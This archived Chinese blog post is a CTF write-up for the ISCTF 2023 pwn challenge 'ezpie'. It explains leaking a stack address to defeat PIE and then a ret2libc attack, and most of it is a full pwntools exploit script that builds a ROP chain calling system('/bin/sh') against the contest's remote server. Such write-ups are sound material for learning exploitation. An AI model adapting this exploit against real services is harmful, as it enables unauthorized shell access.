---
title: isctf2023 - ezpie
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/12/01/ezpie
published_at: '2023-12-01'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:2d014e859f57402a0a49a0f9ecf7071c7397f17104e6a23770a16b190237d6c5
---

> **原文标题**：isctf2023 - ezpie
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/12/01/ezpie>
> **发布日期**：2023-12-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

NX on, PIE on, Canary off, RELRO full
ghidra分析为64位程序

## 解题思路

栈上放上了func函数的地址，只要把buf填满就可以读到func的地址，
然后就打ret2libc就行

## EXPLOIT

```iseeu
from pwn import *
import LibcSearcher

def payload(lo):
    global sh
    if lo:
        sh = process('ezpie')
    else:
        sh = remote('43.249.195.138', 22188)
    if lo & 0b10:
        gdb.attach(sh)
    elf = ELF('ezpie')

    # payload 1, fill buf to read funcAddr
    sh.sendline(b'0'*35 + b'FLAG')

    sh.recvuntil(b'FLAG\n') # skip
    funcAddr = u64(sh.recv(6) + b'\0\0')
    pieBase = funcAddr - elf.symbols['func']
    putsPlt = pieBase + elf.plt['puts']
    putsGot = pieBase + elf.got['puts']
    retAddr = pieBase + 0x1253
    popRdiAddr = pieBase + 0x1333

    # payload 2, leak libcBase
    sh.sendline(b'0'*88 + p64(popRdiAddr) + p64(putsGot) + p64(putsPlt) + p64(funcAddr))

    sh.recvuntil(b'you\n') # skip
    putsLibc = u64(sh.recv(6) + b'\0\0')
    libc = LibcSearcher.LibcSearcher('puts', putsLibc & 0xfff)
    libcBase = putsLibc - libc.dump('puts')
    systemAddr = libcBase + libc.dump('system')
    shstrAddr = libcBase + libc.dump('str_bin_sh')

    # payload 3, execute system
    sh.sendline(b'0'*88 + p64(popRdiAddr) + p64(shstrAddr) + p64(retAddr) + p64(systemAddr))

    sh.interactive()
```

Done.
